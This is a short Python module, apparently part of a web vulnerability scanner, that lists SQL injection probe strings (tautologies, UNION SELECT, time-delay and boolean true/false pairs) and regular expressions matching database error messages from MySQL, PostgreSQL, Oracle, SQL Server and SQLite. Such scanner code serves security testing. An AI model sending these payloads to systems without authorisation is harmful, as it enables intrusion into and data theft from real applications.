"""Crafted SQLi probes + error-based detection signatures."""

# Payloads are URL-encoded-safe strings. We send each to every param.
PAYLOADS = [
    "'",                          # lone quote -> breaks query
    "\"",
    "' OR '1'='1",
    "' OR '1'='1' -- -",
    "1' AND '1'='1",              # true
    "1' AND '1'='2",              # false (compare responses)
    "' UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL-- -",
    "'; WAITFOR DELAY '0:0:5'-- -",
    "' AND SLEEP(5)-- -",
    "1' ORDER BY 1-- -",
    "1' ORDER BY 100-- -",
]

# Regex signatures that indicate a DB error leaked -> strong SQLi signal.
ERROR_SIGNATURES = [
    r"SQL syntax.*MySQL",
    r"check the manual that corresponds to your",   # generic MySQL/MariaDB 1064 wording
    r"XPATH syntax error",
    r"Unknown column",
    r"mysqli?_(?:fetch|query|num_rows|result|error)",
    r"supplied argument is not a valid MySQL",
    r"Warning.*mysql_",
    r"valid MySQL result",
    r"MySqlClient\.",
    r"PostgreSQL.*ERROR",
    r"Warning.*\Wpg_",
    r"valid PostgreSQL result",
    r"ORA-\d{4,5}",
    r"Microsoft OLE DB Provider for ODBC Drivers",
    r"Microsoft SQL Native Client error",
    r"ODBC SQL Server Driver",
    r"SQLite/JDBCDriver",
    r"SQLite\.Exception",
    r"System\.Data\.SQLite\.SQLiteException",
    r"Unclosed quotation mark after the character string",
]

# Boolean-based signal: true/false payoff strings.
TRUE_PAYLOAD  = "1' AND '1'='1"
FALSE_PAYLOAD = "1' AND '1'='2"